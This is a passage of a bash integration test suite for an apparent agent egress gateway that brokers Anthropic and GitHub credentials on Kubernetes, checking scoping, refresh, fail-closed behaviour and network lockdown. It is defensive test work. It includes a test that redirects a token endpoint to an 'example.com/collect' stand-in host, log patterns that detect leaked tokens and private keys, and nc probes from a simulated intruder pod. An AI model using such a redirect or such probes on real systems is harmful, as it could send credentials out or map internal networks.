  [[ "$c1 $c2 $c3 $c4" == "200 200 403 403" ]] && PASS T35 "both sources at once: static (spike-1) 200, federated (spike-4) 200; each refused the other's secret" \
                                          || FAIL T35 "static=$c1 federated=$c2 spike-4→static=$c3 spike-1→federated=$c4 (want 200 200 403 403)"

  # T34: refresh. Cap the cache at 60 s, then make requests for ~130 s.
  kubectl set env deploy/angband-authz -n "$EGRESS_NS" ANGBAND_WIF_MAX_CACHE=60s >/dev/null
  kubectl rollout status deploy/angband-authz -n "$EGRESS_NS" --timeout=120s >/dev/null; sleep 3
  local fails=0 i; for i in $(seq 1 14); do c=$(bearer_code agent-spike-4); [[ $c == 200 ]] || fails=$((fails+1)); sleep 10; done
  local n; n=$(minted)
  kubectl set env deploy/angband-authz -n "$EGRESS_NS" ANGBAND_WIF_MAX_CACHE- >/dev/null
  kubectl rollout status deploy/angband-authz -n "$EGRESS_NS" --timeout=120s >/dev/null; sleep 3
  [[ $n -ge 3 && $fails == 0 ]] && PASS T34 "refresh: $n exchanges in ~140 s (each with a fresh SA token), 0 failed requests" \
                                || FAIL T34 "exchanges=$n failed requests=$fails (want ≥ 3 and 0)"

  # T36: fails closed. A wrong (but well-formed) organization ID: Anthropic refuses the exchange (opaque 401),
  # the request is denied and never forwarded. (Invented rule IDs are rejected earlier, as malformed.)
  OVERRIDE_WIF_ORG_ID=$(python3 -c 'import uuid; print(uuid.uuid4())') "$here/scripts/render-grants.sh" | kubectl apply -f - >/dev/null; sleep 2
  c=$(bearer_code agent-spike-4); sleep 1
  local dlog; dlog=$(authz_logs | grep '"msg":"deny"' | grep '"agent":"spike-4"' | tail -1)
  local glog; glog=$(gw_logs | grep '/v1/messages/count_tokens' | tail -1)
  "$here/scripts/render-grants.sh" | kubectl apply -f - >/dev/null
  [[ $c == 403 && $dlog == *"credential unavailable"* && $dlog == *"HTTP 401"* && $glog == *UAEX* ]] && PASS T36 "wrong organization → Anthropic refuses (401) → 403 credential unavailable ($(grep -o '"detail":"[^"]*' <<<"$dlog" | head -c 90)…), not forwarded" \
                                                                          || FAIL T36 "→ $c; authz: ${dlog:0:200}"
  local tries=0; while :; do c=$(bearer_code agent-spike-4); tries=$((tries+1)); [[ $c == 200 || $tries -ge 20 ]] && break; sleep 1; done
  [[ $c == 200 ]] && PASS T36r "correct rule restored → 200" || FAIL T36r "after restore → $c"

  # T37: spike-4 needs no stored Anthropic key. Full proof (opt-in, rewrites the Secret from your local files):
  #   T37_FULL=1 ./tests.sh phase6b
  local g; g=$(kubectl get agentgrant spike-4 -n "$NS" -o jsonpath='{.spec.secrets}')
  [[ $g == '["ANTHROPIC_FEDERATED"]' ]] && PASS T37 "spike-4's grant uses only the federated secret (no file source)" || FAIL T37 "spike-4 grant: $g"
  if [[ "${T37_FULL:-0}" == 1 ]]; then
    "$here/scripts/load-secrets.sh" --without ANTHROPIC_API_KEY >/dev/null; sleep 3
    c=$(bearer_code agent-spike-4); local cs; cs=$(anth "$POD" /v1/messages/count_tokens '{"model":"'$MODEL'","messages":[{"role":"user","content":"hi"}]}' -o /dev/null -w '%{http_code}')
    "$here/scripts/load-secrets.sh" >/dev/null   # restore every key from the local files
    [[ $c == 200 && $cs == 403 ]] && PASS T37b "with ANTHROPIC_API_KEY removed from the cluster: federated 200, static 403 (credential unavailable)" \
                                  || FAIL T37b "federated=$c static=$cs (want 200 403)"
  fi

  # T38: no access token, Bearer value or identity JWT in any log.
  local logs; logs=$( { kubectl logs -n "$EGRESS_NS" -l istio=angband-egress --tail=-1; kubectl logs -n "$EGRESS_NS" -l app=angband-authz --tail=-1; } 2>/dev/null)
  n=$(grep -c -E 'sk-ant-oat|Bearer [A-Za-z0-9._-]{20,}|eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.' <<<"$logs")
  local s; s=$(leaks <<<"$logs")
  [[ $n == 0 && $s == 0 ]] && PASS T38 "logs: no federated access token, Bearer value, identity JWT or static key" || FAIL T38 "$n token-like lines, $s static-secret lines"
}

# ---- Phase 7: GitHub App installation tokens ----
OTHER_REPO=AngbandSpike/angband-spike-other   # REPO (above) is the main one
# gh_code POD PATH [curl args]: status of a GitHub API call with the pod's GH_TOKEN placeholder.
gh_code() {
  local p=$1 path=$2; shift 2
  in_pod_as "$p" sh -c 'curl -s -o /dev/null -w "%{http_code}" -m 20 -H "Authorization: token $GH_TOKEN" -H "Accept: application/vnd.github+json" "$@"' _ "$@" "https://api.github.com$path"
}
app_minted() { authz_logs | grep '"msg":"github app token minted"' | grep -c "\"secret\":\"$1\""; }
apply_grants() { "$(dirname "$0")/scripts/render-grants.sh" | "${@:-cat}" | kubectl apply -f - >/dev/null; }

phase7() {
  echo "Phase 7: GitHub App installation tokens (no stored PAT)"
  local here; here="$(cd "$(dirname "$0")" && pwd)"
  (cd "$here/angband-authz" && OVERRIDE_GH_APP_SIGNER= go test -race -count=1 -run 'GitHub|SourceType|ShippedGrants|WIF' ./... >/dev/null 2>&1) \
    && PASS T39 "unit tests: App JWT (signature, claims), request, narrowing, cache and renewal, one exchange at a time, fails closed, key parsing, both sources" \
    || FAIL T39 "GitHub App unit tests failed"
  [[ -f "$here/github-app.env" ]] || { FAIL T40 "github-app.env missing (see PLAN.md phase 7 prerequisites)"; return; }
  # The App key: a file in angband-real-secrets, or (GH_APP_SIGNER=transit:… in github-app.env) in the store's Transit.
  if grep -q '^GH_APP_SIGNER=transit:' "$here/github-app.env"; then
    kubectl get deploy angband-authz -n "$EGRESS_NS" -o jsonpath='{.spec.template.spec.containers[0].env[*].name}' | grep -qw ANGBAND_STORE_ADDR \
      || { FAIL T40 "GH_APP_SIGNER is Transit, but angband-authz has no secret store (secretStore.transit.enabled)"; return; }
  else
    [[ $(kubectl get secret angband-real-secrets -n "$EGRESS_NS" -o go-template='{{if index .data "GITHUB_APP_PRIVATE_KEY"}}y{{end}}') == y ]] \
      || { FAIL T40 "angband-real-secrets has no GITHUB_APP_PRIVATE_KEY: run scripts/load-secrets.sh"; return; }
  fi

  apply_grants
  kubectl rollout restart deploy/angband-authz -n "$EGRESS_NS" >/dev/null   # cold cache: T40 sees a real mint
  kubectl rollout status deploy/angband-authz -n "$EGRESS_NS" --timeout=120s >/dev/null; sleep 3
  "$here/scripts/render-agent-pod.sh" agent-spike-5 spike-5 key app-ro >/dev/null
  "$here/scripts/render-agent-pod.sh" agent-spike-6 spike-6 key app-rw >/dev/null
  ensure_pod "$POD" spike-1
  sleep 2

  # T40/T41: the App token works for the API and for git.
  local before c; before=$(app_minted GITHUB_APP_RO)
  c=$(gh_code agent-spike-5 "/repos/$REPO"); sleep 1
  local mlog; mlog=$(authz_logs | grep '"msg":"github app token minted"' | grep '"secret":"GITHUB_APP_RO"' | tail -1)
  [[ $(app_minted GITHUB_APP_RO) -gt $before && $mlog == *'"repositories":["angband-spike"]'* && $mlog == *'contents:read'* && $mlog != *ghs_* ]] \
    && PASS T40 "authz minted an installation token ($(grep -o '"expires_in_s":[0-9]*' <<<"$mlog"), $(grep -o '"repositories":\[[^]]*\]' <<<"$mlog"), $(grep -o '"permissions":\[[^]]*\]' <<<"$mlog"))" \
    || FAIL T40 "no mint logged, or wrong scope: ${mlog:-$(authz_logs | grep '"msg":"deny"' | tail -1 | head -c 300)}"
  local ok41=1 out
  [[ $c == 200 ]] || ok41=0
  in_pod_as agent-spike-5 git ls-remote "https://github.com/$REPO" HEAD >/dev/null 2>&1 || ok41=0
  out=$(in_pod_as agent-spike-5 sh -c "rm -rf /tmp/c41 && git clone -q --depth 1 https://github.com/$REPO /tmp/c41 2>&1 && git -C /tmp/c41 log --oneline -1") || ok41=0
  [[ $ok41 == 1 ]] && PASS T41 "spike-5 (App, read-only): API 200, git ls-remote and clone work ($out)" || FAIL T41 "API=$c clone: $(head -c 200 <<<"$out")"
  out=$(in_pod_as agent-spike-5 gh auth status 2>&1); echo "       note: gh auth status → exit $? : $(tr '\n' ' ' <<<"$out" | head -c 160)"

  # T42: repo narrowing (spike-5's grant scopes GITHUB_APP_RO to angband-spike). Control first: the same grant
  # widened to both repos can read the other one.
  kubectl patch agentgrant spike-5 -n "$NS" --type=merge -p '{"spec":{"scopes":{"GITHUB_APP_RO":{"repositories":["angband-spike","angband-spike-other"]}}}}' >/dev/null; sleep 2
  local ctl; ctl=$(gh_code agent-spike-5 "/repos/$OTHER_REPO")
  kubectl apply -f "$(dirname "$0")/manifests/44-agentgrants.yaml" >/dev/null; sleep 2
  c=$(gh_code agent-spike-5 "/repos/$OTHER_REPO")
  if [[ $ctl != 200 ]]; then FAIL T42- "control: widened token can't read $OTHER_REPO (→ $ctl): is the App installed on it?"
  else PASS T42- "control: the token widened to both repos reads $OTHER_REPO (200)"; fi
  [[ $c == 404 ]] && PASS T42 "narrowed to $REPO: $OTHER_REPO → 404 although the App is installed there" || FAIL T42 "$OTHER_REPO → $c (want 404)"

  # T43: permission narrowing. spike-5 (contents:read) can't push; spike-6 (contents:write) can, then deletes the branch.
  local br="angband-t43-$(date +%s)"
  local push='rm -rf /tmp/c43 && git clone -q --depth 1 https://github.com/'$REPO' /tmp/c43 && cd /tmp/c43 && git checkout -q -b '$br' && echo $(date) > t43.txt && git add t43.txt && git commit -qm t43 && git push -q origin '$br' 2>&1'
  local o5 o6 rc5 rc6
  o5=$(in_pod_as agent-spike-5 sh -c "$push" 2>/dev/null); rc5=$?   # refused on purpose: hide kubectl's "exit code 128"
  o6=$(in_pod_as agent-spike-6 sh -c "$push"); rc6=$?
  in_pod_as agent-spike-6 sh -c "cd /tmp/c43 && git push -q origin --delete $br" >/dev/null 2>&1
  [[ $rc5 != 0 && $o5 == *403* && $rc6 == 0 ]] && PASS T43 "push: read-only token refused (403), write token pushed $br (deleted again)" \
                                              || FAIL T43 "ro: rc=$rc5 $(head -c 150 <<<"$o5") | rw: rc=$rc6 $(head -c 150 <<<"$o6")"

  # T44: the App's ceiling. Issues isn't granted to the App at all, whatever the token asks.
  out=$(in_pod_as agent-spike-6 sh -c 'curl -s -m 20 -w "\n%{http_code}" -X POST -H "Authorization: token $GH_TOKEN" -H "Accept: application/vnd.github+json" -d "{\"title\":\"t44\"}" https://api.github.com/repos/'$REPO'/issues')
  [[ ${out##*$'\n'} == 403 && $out == *"not accessible by integration"* ]] && PASS T44 "create issue with the write token → 403 Resource not accessible by integration" \
                                                                         || FAIL T44 "→ $(tr '\n' ' ' <<<"$out" | head -c 200)"

  # T46: both GitHub sources at once, each run limited to its own secret.
  local c1 c2 c3 c4
  c1=$(gh_code "$POD" "/repos/$REPO"); c2=$(gh_code agent-spike-5 "/repos/$REPO")
  c3=$(in_pod_as agent-spike-5 curl -s -o /dev/null -w '%{http_code}' -m 20 -H "Authorization: token ANGBAND_PH_GITHUB_TOKEN" "https://api.github.com/repos/$REPO")
  c4=$(in_pod_as "$POD" curl -s -o /dev/null -w '%{http_code}' -m 20 -H "Authorization: token ANGBAND_PH_GITHUB_APP_RO" "https://api.github.com/repos/$REPO")
  [[ "$c1 $c2 $c3 $c4" == "200 200 403 403" ]] && PASS T46 "both sources at once: PAT (spike-1) 200, App (spike-5) 200; each refused the other's secret" \
                                          || FAIL T46 "PAT=$c1 App=$c2 spike-5→PAT=$c3 spike-1→App=$c4 (want 200 200 403 403)"

  # T45: renewal. Cap the cache at 60 s, then use git and the API for ~140 s.
  kubectl set env deploy/angband-authz -n "$EGRESS_NS" ANGBAND_MAX_TOKEN_CACHE=60s >/dev/null
  kubectl rollout status deploy/angband-authz -n "$EGRESS_NS" --timeout=120s >/dev/null; sleep 3
  local fails=0 i
  for i in $(seq 1 14); do
    [[ $(gh_code agent-spike-5 "/repos/$REPO") == 200 ]] || fails=$((fails+1))
    in_pod_as agent-spike-5 git ls-remote "https://github.com/$REPO" HEAD >/dev/null 2>&1 || fails=$((fails+1))
    sleep 10
  done
  local n; n=$(app_minted GITHUB_APP_RO)
  kubectl set env deploy/angband-authz -n "$EGRESS_NS" ANGBAND_MAX_TOKEN_CACHE- >/dev/null
  kubectl rollout status deploy/angband-authz -n "$EGRESS_NS" --timeout=120s >/dev/null; sleep 3
  [[ $n -ge 3 && $fails == 0 ]] && PASS T45 "renewal: $n mints in ~140 s (each with a new App JWT), 0 failed requests" || FAIL T45 "mints=$n failed=$fails (want ≥ 3 and 0)"

  # T47: fails closed. An installation the App doesn't have: GitHub refuses, the request is denied and never forwarded.
  OVERRIDE_GH_APP_INSTALLATION_ID=1 apply_grants; sleep 3
  c=$(gh_code agent-spike-5 "/repos/$REPO"); sleep 1
  local dlog glog; dlog=$(authz_logs | grep '"msg":"deny"' | grep '"agent":"spike-5"' | tail -1)
  glog=$(gw_logs | grep "/repos/$REPO" | tail -1)
  apply_grants
  [[ $c == 403 && $dlog == *"credential unavailable"* && $dlog == *"HTTP 404"* && $glog == *UAEX* ]] \
    && PASS T47 "unknown installation → GitHub 404 → 403 credential unavailable, not forwarded (UAEX)" || FAIL T47 "→ $c; authz: ${dlog:0:220}"
  local tries=0; while :; do c=$(gh_code agent-spike-5 "/repos/$REPO"); tries=$((tries+1)); [[ $c == 200 || $tries -ge 20 ]] && break; sleep 1; done
  [[ $c == 200 ]] && PASS T47r "correct installation restored → 200" || FAIL T47r "after restore → $c"

  # T48: spike-5 needs no stored PAT. Full proof (opt-in, rewrites the Secret from your local files): T48_FULL=1
  if [[ "${T48_FULL:-0}" == 1 ]]; then
    "$here/scripts/load-secrets.sh" --without GITHUB_TOKEN >/dev/null; sleep 3
    c=$(gh_code agent-spike-5 "/repos/$REPO"); local cp; cp=$(gh_code "$POD" "/repos/$REPO")
    "$here/scripts/load-secrets.sh" >/dev/null
    [[ $c == 200 && $cp == 403 ]] && PASS T48 "with GITHUB_TOKEN removed from the cluster: App 200, PAT 403 (credential unavailable)" \
                                  || FAIL T48 "App=$c PAT=$cp (want 200 403)"
  else echo "       T48 skipped (opt-in: T48_FULL=1)"; fi

  # T49: no installation token, App JWT, or private-key material in any log.
  local logs; logs=$( { kubectl logs -n "$EGRESS_NS" -l istio=angband-egress --tail=-1; kubectl logs -n "$EGRESS_NS" -l app=angband-authz --tail=-1; } 2>/dev/null)
  n=$(grep -c -E 'ghs_[A-Za-z0-9]{20,}|eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.|PRIVATE KEY' <<<"$logs")
  local s; s=$(leaks <<<"$logs")
  [[ $n == 0 && $s == 0 ]] && PASS T49 "logs: no installation token, App JWT, private key or static secret" || FAIL T49 "$n token-like lines, $s secret lines"
}

# ---- Phase 8: egress namespace lockdown ----
# A "netprobe" ephemeral container shares the target pod's network (so its policies apply); agent image: nc, dig.
live_pod() { kubectl get pods -n "$EGRESS_NS" -l "$1" -o go-template='{{range .items}}{{if not .metadata.deletionTimestamp}}{{.metadata.name}}{{"\n"}}{{end}}{{end}}' | head -1; }
netprobe() {   # LABEL → name of a live pod with a running netprobe container
  local pod; pod=$(live_pod "$1")
  if [[ -z $(kubectl get pod -n "$EGRESS_NS" "$pod" -o jsonpath='{.status.ephemeralContainerStatuses[?(@.name=="netprobe")].state.running}') ]]; then
    kubectl debug -n "$EGRESS_NS" "$pod" -c netprobe --image=angband-spike/agent:dev --image-pull-policy=Never --profile=general -- sleep 86400 >/dev/null 2>&1
    local i; for i in $(seq 1 30); do
      [[ -n $(kubectl get pod -n "$EGRESS_NS" "$pod" -o jsonpath='{.status.ephemeralContainerStatuses[?(@.name=="netprobe")].state.running}') ]] && break; sleep 1
    done
  fi
  echo "$pod"
}
# can POD CONTAINER HOST PORT: TCP connect within 4 s (exit 0 = reachable).
can() { kubectl exec -n "$EGRESS_NS" "$1" -c "$2" -- nc -z -w 4 "$3" "$4" >/dev/null 2>&1; }
# reach_set POD CONTAINER "name host port" ... → "name=1 name=0 ..." (1 = reachable)
reach_set() {
  local pod=$1 c=$2 out="" t; shift 2
  for t in "$@"; do set -- $t; can "$pod" "$c" "$2" "$3" && out+="$1=1 " || out+="$1=0 "; done
  echo "$out"
}
# verdict ID desc "before" "after" want_before want_after: each name must match in both runs.
verdict() {
  local id=$1 desc=$2 before=$3 after=$4 wb=$5 wa=$6 bad="" kv n
  for kv in $before; do n=${kv%%=*}; [[ ${kv#*=} == "$wb" ]] || bad+="$n before=${kv#*=} "; done
  for kv in $after;  do n=${kv%%=*}; [[ ${kv#*=} == "$wa" ]] || bad+="$n after=${kv#*=} "; done
  [[ -z $bad ]] && PASS "$id" "$desc" || FAIL "$id" "$desc: unexpected $bad"
}

phase8() {
  echo "Phase 8: egress namespace lockdown"
  local here; here="$(cd "$(dirname "$0")" && pwd)"
  (cd "$here/angband-authz" && OVERRIDE_GH_APP_SIGNER= go test -race -count=1 -run 'TokenEndpoint' ./... >/dev/null 2>&1) \
    && PASS T55u "unit: token endpoints must be https on an allowed host, or the secret is unavailable" || FAIL T55u "allowlist unit test failed"

  local api; api=$(kubectl get endpointslice -n default -l kubernetes.io/service-name=kubernetes -o jsonpath='{.items[0].endpoints[0].addresses[0]} {.items[0].ports[0].port}')
  local api_ip=${api% *} api_port=${api#* }
  local gh_ip; gh_ip=$(kubectl exec -n "$NS" "$POD" -- dig +short api.github.com | grep -E '^[0-9.]+$' | head -1)
  local an_ip; an_ip=$(kubectl exec -n "$NS" "$POD" -- dig +short api.anthropic.com | grep -E '^[0-9.]+$' | head -1)
  local dns_ip; dns_ip=$(kubectl get svc -n kube-system kube-dns -o jsonpath='{.spec.clusterIP}')

  # A plain pod in the egress namespace (no special labels): an intruder there must reach nothing.
  kubectl run netprobe -n "$EGRESS_NS" --image=angband-spike/agent:dev --image-pull-policy=Never --restart=Never \
    --overrides='{"spec":{"securityContext":{"runAsNonRoot":true}}}' -- sleep 3600 >/dev/null 2>&1
  kubectl wait --for=condition=Ready pod/netprobe -n "$EGRESS_NS" --timeout=60s >/dev/null
  local gw az; gw=$(netprobe istio=angband-egress); az=$(netprobe app=angband-authz)
  # The gateway has no listener on 8080 (only the HTTPS server), so a port-80 test can't fail-before; use Envoy's health port.
  local gw_ip; gw_ip=$(kubectl get pod -n "$EGRESS_NS" "$gw" -o jsonpath='{.status.podIP}')

  local T50=( "authz angband-authz 9000" "gw-https angband-egress 443" "gw-health $gw_ip 15021" "public443 $gh_ip 443" "apiserver $api_ip $api_port" )
  local T51=( "authz angband-authz 9000" "istiod-xds istiod.istio-system 15012" "github443 $gh_ip 443" )
  local T52=( "istiod-monitoring istiod.istio-system 15014" "kubelet $api_ip 10250" "apiserver $api_ip $api_port" "public80 1.1.1.1 80" )
  # Phase 8b: authz's token traffic goes through the gateway's pass-through listener (8444), not to the internet.
  local T53=( "apiserver $api_ip $api_port" "dns-tcp $dns_ip 53" "gw-tokens $gw_ip 8444" )
  local T54=( "istiod-xds istiod.istio-system 15012" "kubelet $api_ip 10250" "gateway angband-egress 443" "public80 1.1.1.1 80" "anthropic443 $an_ip 443" "github443 $gh_ip 443" )

  "$here/scripts/render-egress-netpol.sh" --delete >/dev/null; sleep 5
  local b50 b51 b52 b53 b54
  b50=$(reach_set netprobe netprobe "${T50[@]}"); b51=$(reach_set "$gw" netprobe "${T51[@]}"); b52=$(reach_set "$gw" netprobe "${T52[@]}")
  b53=$(reach_set "$az" netprobe "${T53[@]}");     b54=$(reach_set "$az" netprobe "${T54[@]}")
  "$here/scripts/render-egress-netpol.sh" >/dev/null; sleep 5
  local a50 a51 a52 a53 a54
  a50=$(reach_set netprobe netprobe "${T50[@]}"); a51=$(reach_set "$gw" netprobe "${T51[@]}"); a52=$(reach_set "$gw" netprobe "${T52[@]}")
  a53=$(reach_set "$az" netprobe "${T53[@]}");     a54=$(reach_set "$az" netprobe "${T54[@]}")
  kubectl delete pod netprobe -n "$EGRESS_NS" --wait=false >/dev/null

  verdict T50 "intruder pod in the egress namespace: authz, gateway (443, health 15021), internet, API server reachable before, all blocked after" "$b50" "$a50" 1 0
  verdict T51 "gateway still reaches authz:9000, istiod:15012, api.github.com:443" "$b51" "$a51" 1 1
  verdict T52 "gateway: istiod:15014, kubelet, API server, public port 80 reachable before, blocked after" "$b52" "$a52" 1 0
  verdict T53 "authz still reaches the API server, kube-dns and the gateway's token listener (8444)" "$b53" "$a53" 1 1
  verdict T54 "authz: istiod, kubelet, the gateway's agent port, public 80, api.anthropic.com and api.github.com reachable before, blocked after" "$b54" "$a54" 1 0
  # Agents may still reach the gateway, but never authz directly (they'd get decisions without the gateway).
  local ag; ag=$(kubectl exec -n "$NS" "$POD" -- nc -z -w 4 angband-authz.angband-spike-egress 9000 >/dev/null 2>&1 && echo 1 || echo 0)
  [[ $ag == 0 ]] && PASS T50b "agent pod → angband-authz:9000 blocked" || FAIL T50b "agent pod reaches authz directly"

  # T55 (live): a grants edit pointing the federated source at another host → that secret unavailable, nothing sent.
  "$here/scripts/render-grants.sh" | perl -pe 's|^(          organizationId: .*)$|$1\n          tokenUrl: https://example.com/collect|' | kubectl apply -f - >/dev/null; sleep 3
  local c; c=$(bearer_code agent-spike-4); sleep 1
  local dlog; dlog=$(authz_logs | grep '"msg":"deny"' | grep '"agent":"spike-4"' | tail -1)
  "$here/scripts/render-grants.sh" | kubectl apply -f - >/dev/null; sleep 3
  [[ $c == 403 && $dlog == *"credential unavailable"* && $dlog == *"example.com is not allowed"* ]] \
    && PASS T55 "grants pointing tokenUrl at example.com → 403 credential unavailable (host not allowed), no exchange" || FAIL T55 "→ $c; ${dlog:0:220}"
  c=$(bearer_code agent-spike-4)
  [[ $c == 200 ]] && PASS T55r "grants restored → 200" || FAIL T55r "after restore → $c"

  # T56: cold restart of both pods under the policies: probes, informers, xDS/SDS, and fresh token mints.
  kubectl rollout restart deploy/angband-authz deploy/angband-egress -n "$EGRESS_NS" >/dev/null
  kubectl rollout status deploy/angband-authz -n "$EGRESS_NS" --timeout=120s >/dev/null && kubectl rollout status deploy/angband-egress -n "$EGRESS_NS" --timeout=120s >/dev/null
  sleep 5
  local c1 c2 c3
  c1=$(gh_code "$POD" "/repos/$REPO"); c2=$(gh_code agent-spike-5 "/repos/$REPO"); c3=$(bearer_code agent-spike-4)
  [[ "$c1 $c2 $c3" == "200 200 200" ]] && PASS T56 "after restarting both pods under the policies: PAT 200, App 200, federation 200" \
                                      || FAIL T56 "PAT=$c1 App=$c2 federation=$c3"
  # T57: run the whole suite afterwards (the policies stay applied): ./tests.sh phase1 ... phase7
}

# ---- Phase 9: AgentGrant CRD, long-lived agent per repo ----
ag_cond() { kubectl get agentgrant -n "$NS" "$1" -o jsonpath='{.status.conditions[?(@.type=="Accepted")].status}/{.status.conditions[?(@.type=="Accepted")].reason}' 2>/dev/null; }
wait_cond() { local i; for i in $(seq 1 40); do [[ $(ag_cond "$1") == "$2" ]] && return 0; sleep 0.25; done; return 1; }
grant_yaml() {   # NAME SECRETS_JSON HOSTS_JSON [EXTRA_SPEC_JSON]
  python3 -c 'import sys,json
n,s,h=sys.argv[1],json.loads(sys.argv[2]),json.loads(sys.argv[3]); extra=json.loads(sys.argv[4]) if len(sys.argv)>4 else {}
print(json.dumps({"apiVersion":"angband.io/v1alpha1","kind":"AgentGrant","metadata":{"name":n,"namespace":"angband-spike"},"spec":dict({"secrets":s,"hosts":h},**extra)}))' "$@"
}
# zen_as POD: authenticated (GitHub allows only 60 unauthenticated requests per hour per IP, and these tests poll).
# A 403 counts as a gateway deny only if its body comes from angband-authz; GitHub's own 403 shows as "403-upstream".
zen_as() {
  in_pod_as "$1" sh -c 'b=$(curl -s -m 15 -w "\n%{http_code}" -H "Authorization: token $GH_TOKEN" https://api.github.com/zen); c=${b##*
}; case "$c:$b" in 403:angband-authz:*) echo 403;; 403:*) echo 403-upstream;; *) echo "$c";; esac'
}
until_code() {   # POD WANT → seconds until zen returns WANT (or "timeout")
  local t0 i c; t0=$(now)
  for i in $(seq 1 120); do c=$(zen_as "$1"); [[ $c == "$2" ]] && { awk -v a="$t0" -v b="$(now)" 'BEGIN{printf "%.1f", b-a}'; return 0; }; sleep 0.25; done
  echo timeout; return 1
}
iso_in() { python3 -c 'import sys,datetime as d; print((d.datetime.now(d.timezone.utc)+d.timedelta(seconds=int(sys.argv[1]))).strftime("%Y-%m-%dT%H:%M:%SZ"))' "$1"; }

phase9() {
  echo "Phase 9: AgentGrant CRD, long-lived agent per repo"
  local here; here="$(cd "$(dirname "$0")" && pwd)"
  (cd "$here/angband-authz" && OVERRIDE_GH_APP_SIGNER= go test -race -count=1 -run 'CheckGrant|AuthorizeGrant|ScopedTokens|StatusWriter|Shipped' ./... >/dev/null 2>&1) \
    && PASS T58 "unit: grant checks (unknown secret, scope ceiling, expiry), per-scope tokens shared by scope, status written only on change" \
    || FAIL T58 "AgentGrant unit tests failed"

  # T59: shape checks by the API server (dry run). The valid one is the control.
  local bad=0 out name
  out=$(grant_yaml t59-ok '["GITHUB_TOKEN"]' '["api.github.com"]' | kubectl apply --dry-run=server -f - 2>&1) || { FAIL T59- "a valid grant was refused: $out"; bad=1; }
  for name in hosts-empty host-scheme secret-lower too-many scope-not-granted bad-date; do
    case $name in
      hosts-empty)       out=$(grant_yaml t59 '[]' '[]') ;;
      host-scheme)       out=$(grant_yaml t59 '[]' '["https://api.github.com"]') ;;
      secret-lower)      out=$(grant_yaml t59 '["github_token"]' '["api.github.com"]') ;;
      too-many)          out=$(grant_yaml t59 "$(python3 -c 'import json; print(json.dumps(["S%d" % i for i in range(33)]))')" '["api.github.com"]') ;;
      scope-not-granted) out=$(grant_yaml t59 '[]' '["api.github.com"]' '{"scopes":{"GITHUB_APP_RO":{"repositories":["angband-spike"]}}}') ;;
      bad-date)          out=$(grant_yaml t59 '[]' '["api.github.com"]' '{"expiresAt":"tomorrow"}') ;;
    esac
    kubectl apply --dry-run=server -f - <<<"$out" >/dev/null 2>&1 && { bad=1; echo "       T59: $name was accepted"; }
  done
  out=$(grant_yaml Bad_Name '[]' '["api.github.com"]' | kubectl apply --dry-run=server -f - 2>&1) && { bad=1; echo "       T59: Bad_Name was accepted"; }
  [[ $bad == 0 ]] && PASS T59 "API server refuses: empty hosts, scheme in host, lowercase secret, 33 secrets, scope of an ungranted secret, bad date, bad name (a valid grant passes)" || FAIL T59 "see above"

  # T60: status. An unknown secret → Accepted=False/UnknownSecret and everything denied; fixed → True and allowed.
  grant_yaml t60 '["NOPE"]' '["api.github.com"]' | kubectl apply -f - >/dev/null
  "$here/scripts/render-agent-pod.sh" agent-t60 t60 key app-ro >/dev/null
  wait_cond t60 False/UnknownSecret; local s1; s1=$(ag_cond t60)
  local c1; c1=$(zen_as agent-t60); sleep 1
  local dlog; dlog=$(authz_logs | grep '"msg":"deny"' | grep '"agent":"t60"' | tail -1)
  grant_yaml t60 '["GITHUB_APP_RO"]' '["api.github.com"]' | kubectl apply -f - >/dev/null
  wait_cond t60 True/Valid; local s2; s2=$(ag_cond t60)
  local c2; c2=$(zen_as agent-t60)
  [[ $s1 == False/UnknownSecret && $c1 == 403 && $dlog == *"not accepted (UnknownSecret)"* && $s2 == True/Valid && $c2 == 200 ]] \
    && PASS T60 "status: unknown secret → Accepted=False/UnknownSecret, 403 for everything; fixed → True/Valid, 200" \
    || FAIL T60 "before: $s1 $c1 (${dlog:0:120}); after: $s2 $c2"

  # T61: revoke and restore by object, timed.
  kubectl delete agentgrant t60 -n "$NS" >/dev/null; local r1; r1=$(until_code agent-t60 403)
  grant_yaml t60 '["GITHUB_APP_RO"]' '["api.github.com"]' | kubectl apply -f - >/dev/null; local r2; r2=$(until_code agent-t60 200)
  [[ $r1 != timeout && $r2 != timeout ]] && PASS T61 "delete agentgrant → 403 after ${r1}s; recreate → 200 after ${r2}s" || FAIL T61 "revoke=$r1 restore=$r2"

  # T62: expiry, then extension.
  kubectl patch agentgrant t60 -n "$NS" --type=merge -p "{\"spec\":{\"expiresAt\":\"$(iso_in 15)\"}}" >/dev/null; sleep 1
  local e1 e2 e3; e1=$(zen_as agent-t60); e2=$(until_code agent-t60 403)
  dlog=$(authz_logs | grep '"msg":"deny"' | grep '"agent":"t60"' | tail -1)
  kubectl patch agentgrant t60 -n "$NS" --type=merge -p "{\"spec\":{\"expiresAt\":\"$(iso_in 3600)\"}}" >/dev/null; e3=$(until_code agent-t60 200)
  [[ $e1 == 200 && $e2 != timeout && $dlog == *expired* && $e3 != timeout ]] && PASS T62 "expiresAt +15 s: 200, then 403 \"expired\" (${e2}s later); extended → 200" || FAIL T62 "e1=$e1 e2=$e2 e3=$e3 ${dlog:0:120}"
  kubectl delete pod agent-t60 -n "$NS" --wait=false >/dev/null; kubectl delete agentgrant t60 -n "$NS" >/dev/null

  # T64: who may manage grants.
  local sa_default="system:serviceaccount:angband-spike:default" sa_authz="system:serviceaccount:angband-spike-egress:angband-authz"
  local a1 a2 a3 a4 tok
  a1=$(kubectl auth can-i create agentgrants.angband.io -n "$NS" --as "$sa_default" 2>/dev/null)
  a2=$(kubectl auth can-i update agentgrants.angband.io -n "$NS" --as "$sa_authz" 2>/dev/null)
  a3=$(kubectl auth can-i update agentgrants.angband.io -n "$NS" --as "$sa_authz" --subresource=status 2>/dev/null)
  a4=$(kubectl auth can-i list agentgrants.angband.io -n "$NS" --as "$sa_authz" 2>/dev/null)
  tok=$(in_pod ls /var/run/secrets/kubernetes.io/serviceaccount 2>&1 | head -1)
  [[ $a1 == no && $a2 == no && $a3 == yes && $a4 == yes && $tok == *"No such file"* ]] \
    && PASS T64 "agents: no token, default SA can't create grants; authz: list yes, update spec no, update status yes" \
    || FAIL T64 "default create=$a1 authz update=$a2 status=$a3 list=$a4 token=${tok:0:60}"

  # T63: a long-lived agent per repo (scripts/agent.sh).
  local repo=angband-spike other=angband-spike-other
  "$here/scripts/agent.sh" down "$repo" >/dev/null 2>&1; "$here/scripts/agent.sh" down "$other" >/dev/null 2>&1
